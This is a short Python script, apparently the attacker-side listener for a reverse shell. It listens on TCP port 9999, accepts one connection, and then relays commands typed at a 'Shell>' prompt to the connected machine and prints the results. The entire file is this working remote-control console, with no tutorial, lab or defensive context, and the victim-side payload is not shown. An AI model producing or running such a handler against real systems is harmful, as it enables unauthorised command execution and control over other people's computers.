import socket
import sys

HOST = '0.0.0.0'
PORT = 9999

server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
server.bind((HOST, PORT))
server.listen(1)
print(f"[+] Listening on {PORT}...")
client, addr = server.accept()
print(f"[+] Connection from {addr[0]}:{addr[1]}")

while True:
    try:
        cmd = input("Shell> ") + '\n'
        client.send(cmd.encode())
        # Receive response until no more data
        response = b''
        while True:
            chunk = client.recv(4096)
            if not chunk:
                break
            response += chunk
            if len(chunk) < 4096:
                break
        # Print without carriage returns
        print(response.decode(errors='ignore').replace('\r', ''), end='')
    except KeyboardInterrupt:
        print("\n[!] Exiting")
        client.close()
        server.close()
        sys.exit(0)
    except Exception as e:
        print(f"Error: {e}")
        client.close()
        server.close()
        sys.exit(1)